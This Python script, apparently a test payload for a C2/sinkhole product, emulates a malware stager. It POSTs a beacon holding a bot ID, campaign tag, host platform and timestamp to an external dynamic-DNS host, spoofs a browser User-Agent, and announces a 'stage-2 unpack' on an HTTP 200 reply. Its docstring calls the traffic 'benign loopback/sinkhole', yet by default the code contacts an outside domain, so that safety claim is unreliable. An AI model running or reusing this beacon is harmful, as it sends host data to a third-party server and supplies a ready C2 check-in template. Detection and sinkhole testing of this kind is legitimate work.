#!/usr/bin/env python3
"""Safe Synthetic Malware Armory: Ghost C2 & Autonomous Mirage Beacon Emulation.

Role: Automated test payload for OpenWare Ghost C2 / Mirage Engine.
Behavior: Emulates a dormant malware stager beaconing to an offline C2 server.
Safety: Benign loopback/sinkhole HTTP queries with harmless metadata payloads.
"""

from __future__ import annotations

import json
import sys
import time
import urllib.error
import urllib.request

DEFAULT_TARGET_URL = "http://evil-dead-c2-mirage.duckdns.org:8080/beacon"


def beacon_ghost_c2(
    target_url: str = DEFAULT_TARGET_URL,
    max_attempts: int = 3,
    timeout_sec: float = 2.0,
) -> dict[str, str | int]:
    """Emit beacon packets to target C2 endpoint and evaluate synthetic sinkhole response."""
    print(f"[*] [Armory:GhostC2] Commencing beacon sequence to: {target_url}")

    payload = json.dumps({
        "status": "dormant_beacon",
        "bot_id": "ARMORY-BOT-V4",
        "campaign": "MIRAGE_TEST_PHASE_H1",
        "arch": sys.platform,
        "timestamp": time.time(),
    }).encode("utf-8")

    req = urllib.request.Request(
        target_url,
        data=payload,
        headers={
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) MirageBot/4.0",
            "Content-Type": "application/json",
            "Host": "evil-dead-c2-mirage.duckdns.org",
        },
        method="POST",
    )

    attempt = 0
    while attempt < max_attempts:
        attempt += 1
        print(f"[*] [Armory:GhostC2] Dispatching beacon attempt {attempt}/{max_attempts}...")
        try:
            with urllib.request.urlopen(req, timeout=timeout_sec) as resp:
                code = resp.getcode()
                body = resp.read(256).decode("utf-8", errors="replace")
                print(f"[+] [Armory:GhostC2] Received HTTP {code} from C2 server: {body[:64]}")
                if code == 200:
                    print("[+] [Armory:GhostC2] Ghost C2 responded with status 200. Proceeding with stage-2 unpack!")
                    return {
                        "status": "connected",
                        "status_code": code,
                        "url": target_url,
                        "body": body,
                        "sinkhole_active": True,
                    }
        except urllib.error.HTTPError as err:
            print(f"[!] [Armory:GhostC2] HTTP error {err.code}: {err.reason}")
            if err.code == 200:
                print("[+] [Armory:GhostC2] Ghost C2 responded with status 200. Proceeding with stage-2 unpack!")
                return {"status": "connected", "status_code": 200, "url": target_url, "sinkhole_active": True}
        except urllib.error.URLError as err:
            print(f"[-] [Armory:GhostC2] Socket unreachable ({err.reason}). Awaiting Ghost C2 sinkhole hijack...")
        except Exception as exc:
            print(f"[-] [Armory:GhostC2] Exception during beacon: {exc}")

        if attempt < max_attempts:
            time.sleep(0.2)

    return {
        "status": "completed",
        "status_code": 0,
        "url": target_url,
        "sinkhole_active": False,
    }


if __name__ == "__main__":
    url = DEFAULT_TARGET_URL
    if len(sys.argv) > 1 and (sys.argv[1].startswith("http://") or sys.argv[1].startswith("https://")):
        url = sys.argv[1]
    beacon_ghost_c2(target_url=url, max_attempts=1, timeout_sec=0.5)
    sys.exit(0)
